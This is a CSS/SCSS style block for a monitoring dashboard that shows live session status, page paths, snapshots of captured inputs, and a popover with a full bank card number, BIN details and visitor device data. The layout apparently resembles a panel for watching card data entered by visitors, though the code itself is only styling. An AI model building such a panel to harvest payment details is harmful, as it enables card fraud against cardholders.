            border-style: dashed;
            cursor: pointer;
            transition: all 0.2s;

            .p-key {
              color: #999;
              margin-right: 4px;
            }

            .p-val {
              font-weight: bold;
              color: #333;
            }

            .copy-hint {
              margin-left: 5px;
              font-size: 10px;
              color: #bfbfbf;
              opacity: 0;
            }

            &:hover {
              border-color: #1890ff;
              color: #1890ff;

              .copy-hint {
                opacity: 1;
              }
            }
          }

          &.empty-pill {
            color: #bfbfbf;
          }
        }
      }

      .row-bottom {
        display: flex;
        align-items: center;
        gap: 12px;
        font-size: 12px;

        .current-status-tag {
          color: #fa8c16;
          background: #fff7e6;
          padding: 1px 6px;
          border-radius: 2px;
        }

        .path-chain {
          color: #bfbfbf;
          display: flex;
          align-items: center;
          gap: 5px;

          .path-node {
            cursor: pointer;
            color: #8c8c8c;
            padding: 0 4px;
            border-radius: 2px;

            &:hover {
              color: #1890ff;
              background: #e6f7ff;
            }

            &.is-last {
              color: #333;
              font-weight: bold;
            }
          }

          i {
            font-size: 10px;
          }
        }
      }
    }

    // 操作列
    .col-ops {
      display: flex;
      align-items: center;
      gap: 10px;

      .icon-actions {
        display: flex;
        gap: 12px;
        margin-left: 10px;
        border-left: 1px solid #f0f0f0;
        padding-left: 15px;

        .icon-btn {
          font-size: 16px;
          color: #bfbfbf;
          cursor: pointer;

          &:hover {
            color: #1890ff;
          }

          &.disconnect:hover {
            color: #ff4d4f;
          }
        }
      }
    }

    // 展开的历史面板
    .expanded-history-panel {
      width: 100%;
      margin-top: 15px;
      padding-top: 15px;
      border-top: 1px solid #f0f0f0;
      background: #fafafa;
      padding: 10px;

      .node-page {
        font-weight: bold;
        color: #1890ff;
        font-size: 13px;
      }

      .snapshot-mini-list {
        margin-top: 8px;

        .mini-snapshot {
          font-size: 12px;
          margin-bottom: 5px;
          color: #666;

          .snap-time {
            color: #bbb;
            margin-right: 8px;
          }

          .snap-kv {
            background: #eee;
            padding: 2px 6px;
            border-radius: 2px;
            margin-right: 5px;
            cursor: copy;

            &:hover {
              background: #1890ff;
              color: #fff;
            }
          }
        }
      }
    }
  }
}

// 操作组样式
.operation-group {
  display: flex;
  align-items: center;

  .margin-right-10 {
    margin-right: 10px;
  }

  .el-button-group {
    display: flex;

    .el-button--mini {
      padding: 7px 12px;
      height: 28px;
    }

    .dropdown-arrow-btn {
      padding: 7px 4px;
      margin-left: -1px;
      width: 22px;
    }
  }
}

// 下拉框样式
.el-dropdown-menu.monitor-dropdown {
  margin-top: 5px !important;
  padding: 5px 0;
  border: 1px solid #ebeef5;
  box-shadow: 0 2px 12px 0 rgba(0, 0, 0, 0.1);

  .el-dropdown-menu__item {
    font-size: 12px;
    padding: 0 16px;
    line-height: 32px;
    display: flex;
    align-items: center;
    color: #606266;

    i {
      margin-right: 8px;
      font-size: 14px;
      width: 14px;
      text-align: center;
    }

    &.el-dropdown-menu__item--divided {
      margin-top: 6px;
      border-top: 1px solid #ebeef5;

      &:before {
        display: none;
      }
    }

    &.text-success {
      color: #67C23A !important;

      i {
        color: #67C23A;
      }
    }

    &.text-danger {
      color: #F56C6C !important;

      i {
        color: #F56C6C;
      }
    }

    &:not(.is-disabled):hover {
      background-color: #ecf5ff;
      color: #66b1ff;
    }
  }
}

// 卡片详情Popover样式（完全匹配截图）
.card-detail-popover {
  padding: 0 !important;
  border-radius: 8px;
  box-shadow: 0 4px 20px rgba(0, 0, 0, 0.15) !important;
  border: 1px solid #ebeef5;

  .popover-card-content {
    width: 100%;
    overflow: hidden;
  }

  // 校验提示（匹配截图）
  .verify-tip {
    color: #e6a23c;
    font-size: 14px;
    padding: 10px 20px;
    background: #fff7e6;
    border-bottom: 1px solid #f5f5f5;
  }

  // 卡样式切换标签（匹配截图）
  .card-style-tabs {
    margin: 15px 20px;
    font-size: 14px;
    line-height: 32px;
    display: flex;
    align-items: center;

    .el-button {
      margin-left: 10px;
      padding: 2px 10px;
      height: 32px;
      &.active {
        background: #1890ff;
        color: #fff;
        border-color: #1890ff;
      }
      &.plain {
        background: #fff;
        color: #666;
        border-color: #dcdfe6;
      }
    }
  }

  // 卡片+右侧信息布局（匹配截图）
  .card-info-row {
    display: flex;
    gap: 25px;
    padding: 0 20px 20px;
    align-items: flex-start;
  }

  // 卡片展示区（匹配截图）
  .card-visual-section {
    flex: none;
  }

  .card-img-container {
    position: relative;
    width: 480px;
    height: 280px;
  }

  // 常规样式卡片（完全匹配截图）
  .bank-card-normal {
    width: 480px;
    height: 280px;
    background: #1a1a2e;
    border-radius: 12px;
    padding: 30px;
    color: #fff;
    box-shadow: 0 4px 12px rgba(0, 0, 0, 0.2);

    // 左上角芯片（匹配截图2，对齐左边框）
    .card-chip {
      position: absolute;
      top: 30px;
      left: 30px;
      width: 60px;
      height: 45px;
      background: linear-gradient(145deg, #d4b86a 0%, #f9e272 50%, #b8860b 100%);
      border-radius: 6px;
      display: flex;
      align-items: center;
      justify-content: center;
      img {
        width: 50px;
        height: 35px;
        object-fit: contain;
      }
    }

    // 右上角品牌（匹配截图）
    .card-brand {
      position: absolute;
      top: 30px;
      right: 30px;
      font-size: 24px;
      font-weight: bold;
      color: #fff;
    }

    // 卡号（匹配截图格式+加粗）
    .card-number-display {
      font-family: 'OCR A Std', 'Courier New', monospace;
      font-size: 28px;
      font-weight: 700;
      letter-spacing: 4px;
      margin-top: 100px;
      text-align: left;
    }

    // 底部信息（匹配截图布局）
    .card-footer-info {
      display: flex;
      justify-content: space-between;
      margin-top: 40px;
      font-size: 14px;
      width: 100%;

      .info-block {
        .label {
          display: block;
          font-size: 10px;
          color: #888;
          margin-bottom: 5px;
        }
        .value {
          font-weight: bold;
          letter-spacing: 1px;
        }
      }
    }
  }

  // 精简样式卡片
  .bank-card-simple {
    width: 480px;
    height: 280px;
    background: #f5f5f5;
    border-radius: 12px;
    padding: 30px;
    color: #333;
    box-shadow: 0 4px 12px rgba(0, 0, 0, 0.1);
    .simple-content {
      margin-top: 80px;
      .simple-brand {
        font-size: 20px;
        font-weight: bold;
        margin-bottom: 10px;
      }
      .simple-number {
        font-size: 22px;
        letter-spacing: 2px;
        margin-bottom: 10px;
      }
      .simple-expiry {
        font-size: 16px;
        color: #666;
      }
    }
  }

  // 右侧BIN信息区（匹配截图）
  .bin-info-section {
    flex: none;
    width: 250px;
    display: flex;
    flex-direction: column;
    gap: 15px;
    padding-top: 30px;

    .bin-info-item {
      display: flex;
      gap: 10px;
      .bin-label {
        width: 80px;
        color: #666;
        text-align: right;
        font-size: 14px;
      }
      .bin-value {
        flex: 1;
        color: #333;
        font-weight: 500;
        font-size: 14px;
      }
    }

    .bin-action {
      margin-top: 20px;
      a {
        color: #1890ff;
        text-decoration: underline;
        cursor: pointer;
        font-size: 14px;
      }
    }
  }

  // 浏览器UA + 设备详情（匹配截图）
  .device-info-row {
    margin: 0 20px 20px;
    display: flex;
    flex-direction: column;
    gap: 10px;
    padding: 10px 20px;
    background: #f8f9fa;
    border-radius: 8px;

    .info-item {
      .info-label {
        display: inline-block;
        width: 100px;
        font-weight: bold;
        color: #666;
        font-size: 14px;
      }
      .info-value {
        color: #333;
        font-size: 13px;
        word-break: break-all;
      }
    }
  }
}

// 历史弹窗样式
.history-popover {
  padding: 0 !important;

  .popover-content {
    .popover-title {
      background: #1890ff;
      color: #fff;
      padding: 8px 12px;
      font-weight: bold;
      font-size: 13px;
    }

    .pop-snap-item {
      padding: 10px;
      border-bottom: 1px solid #f0f0f0;

      &:last-child {
        border-bottom: none;
      }

      .snap-time {
        font-size: 11px;
        color: #999;
        margin-bottom: 5px;
      }

      .snap-row {
        font-size: 12px;
        margin-bottom: 3px;
        cursor: pointer;

        .k {
          color: #666;
          margin-right: 5px;
        }

        .v {
          color: #333;
          font-weight: 500;
        }

        &:hover .v {
          color: #1890ff;
          text-decoration: underline;
        }
      }
    }

    .empty-text {
      padding: 20px;
      text-align: center;
      color: #ccc;
      font-size: 12px;
    }
  }
}

// 动画效果
@keyframes shine {
  0% {
    transform: translate(-30%, -30%);
  }

  100% {
    transform: translate(30%, 30%);
  }
}

.staggered-list-enter-active,
.staggered-list-leave-active {
  transition: all 0.5s;
}

.staggered-list-enter,
.staggered-list-leave-to {
  opacity: 0;
  transform: translateX(-30px);
}
.highlight-card-pill {
  background-color: #fff8e6 !important; /* 浅黄背景 */
  border: 2px solid #f59e0b !important; /* 橙色边框 */
  position: relative;
}

/* 高亮标识图标样式 */
.highlight-icon {
  color: #f59e0b;
  margin-left: 4px;
  font-size: 12px;
}

/* 保留你原有样式不变 */
.pill {
  padding: 4px 8px;
  border-radius: 4px;
  margin: 0 8px 8px 0;
  background-color: #f9f9f9;
  border: 1px solid #e5e7eb;
  display: inline-flex;
  align-items: center;
}
.business-pill {
  font-size: 12px;
}
.clickable-copy {
  cursor: pointer;
}
.p-key {
  color: #666;
  margin-right: 4px;
  font-weight: 500;
}
.p-val {
  color: #333;
  margin-right: 4px;
}
.copy-hint {
  font-size: 12px;
  color: #999;
}
</style>
